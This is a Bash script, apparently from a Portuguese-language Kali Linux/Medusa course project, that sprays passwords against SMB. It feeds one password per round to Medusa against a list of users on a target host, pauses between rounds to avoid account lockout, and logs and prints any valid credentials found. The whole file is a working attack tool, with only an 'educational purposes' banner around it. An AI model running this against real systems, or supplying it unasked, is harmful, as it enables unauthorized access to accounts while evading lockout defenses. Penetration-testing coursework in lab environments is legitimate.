#!/bin/bash
# =============================================================================
# smb_spray.sh — Password Spraying em SMB com proteção anti-lockout
# Autor: Projeto DIO - Kali Linux & Medusa
# USO: ./smb_spray.sh <host> <lista_usuarios> <lista_senhas> [delay_segundos]
# =============================================================================

HOST=${1:-"192.168.56.102"}
USERS=${2:-"wordlists/users_smb.txt"}
PASSWORDS=${3:-"wordlists/passwords_common.txt"}
DELAY=${4:-300}   # Padrão: 5 minutos entre rodadas

TIMESTAMP=$(date +%Y%m%d_%H%M)
RESULTADO="resultados/smb_spray_${TIMESTAMP}.txt"
LOG="resultados/smb_spray_${TIMESTAMP}.log"

# Cores para output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Banner
echo -e "${CYAN}"
echo "╔═══════════════════════════════════════╗"
echo "║     SMB Password Spraying Tool        ║"
echo "║   ⚠️  SOMENTE PARA FINS EDUCACIONAIS  ║"
echo "╚═══════════════════════════════════════╝"
echo -e "${NC}"

# Validações
if [ ! -f "$USERS" ]; then
  echo -e "${RED}[ERRO] Arquivo de usuários não encontrado: $USERS${NC}"
  exit 1
fi

if [ ! -f "$PASSWORDS" ]; then
  echo -e "${RED}[ERRO] Arquivo de senhas não encontrado: $PASSWORDS${NC}"
  exit 1
fi

# Criar diretório de resultados se não existir
mkdir -p resultados

# Contar entradas
TOTAL_USERS=$(wc -l < "$USERS")
TOTAL_PASS=$(wc -l < "$PASSWORDS")
TOTAL_ROUNDS=$TOTAL_PASS

echo -e "${YELLOW}[*] Alvo:        $HOST${NC}"
echo -e "${YELLOW}[*] Usuários:    $TOTAL_USERS (arquivo: $USERS)${NC}"
echo -e "${YELLOW}[*] Senhas:      $TOTAL_PASS (arquivo: $PASSWORDS)${NC}"
echo -e "${YELLOW}[*] Delay:       ${DELAY}s entre rodadas${NC}"
echo -e "${YELLOW}[*] Resultado:   $RESULTADO${NC}"
echo ""
echo -e "${YELLOW}[*] Iniciando em 5 segundos... (Ctrl+C para cancelar)${NC}"
sleep 5

RODADA=0
ENCONTRADOS=0

while IFS= read -r senha; do
  RODADA=$((RODADA + 1))
  echo "" | tee -a "$LOG"
  echo -e "${CYAN}[*] Rodada $RODADA/$TOTAL_ROUNDS | Senha: '$senha' | $(date '+%H:%M:%S')${NC}" | tee -a "$LOG"

  # Executar Medusa para esta senha
  medusa -h "$HOST" -U "$USERS" -p "$senha" -M smbnt -t 1 -v 3 >> "$RESULTADO" 2>&1

  # Verificar credenciais encontradas nesta rodada
  NOVOS=$(grep "ACCOUNT FOUND" "$RESULTADO" | wc -l)

  if [ "$NOVOS" -gt "$ENCONTRADOS" ]; then
    DIFF=$((NOVOS - ENCONTRADOS))
    echo -e "${GREEN}[!] $DIFF NOVA(S) CREDENCIAL(IS) ENCONTRADA(S) com senha '$senha'!${NC}" | tee -a "$LOG"
    grep "ACCOUNT FOUND" "$RESULTADO" | tail -"$DIFF" | tee -a "$LOG"
    ENCONTRADOS=$NOVOS
  fi

  # Não aguardar após a última rodada
  if [ "$RODADA" -lt "$TOTAL_ROUNDS" ]; then
    echo -e "${YELLOW}[*] Aguardando ${DELAY}s antes da próxima rodada...${NC}" | tee -a "$LOG"
    sleep "$DELAY"
  fi

done < "$PASSWORDS"

# Resumo final
echo "" | tee -a "$LOG"
echo -e "${CYAN}╔═══════════════════════════════════════╗${NC}"
echo -e "${CYAN}║              RESUMO FINAL             ║${NC}"
echo -e "${CYAN}╚═══════════════════════════════════════╝${NC}"
echo -e "  Rodadas executadas: ${RODADA}"
echo -e "  Credenciais encontradas: ${GREEN}${ENCONTRADOS}${NC}"
echo -e "  Arquivo de resultados: $RESULTADO"
echo ""

if [ "$ENCONTRADOS" -gt 0 ]; then
  echo -e "${GREEN}[+] Credenciais válidas encontradas:${NC}"
  grep "ACCOUNT FOUND" "$RESULTADO"
else
  echo -e "${RED}[-] Nenhuma credencial válida encontrada.${NC}"
fi
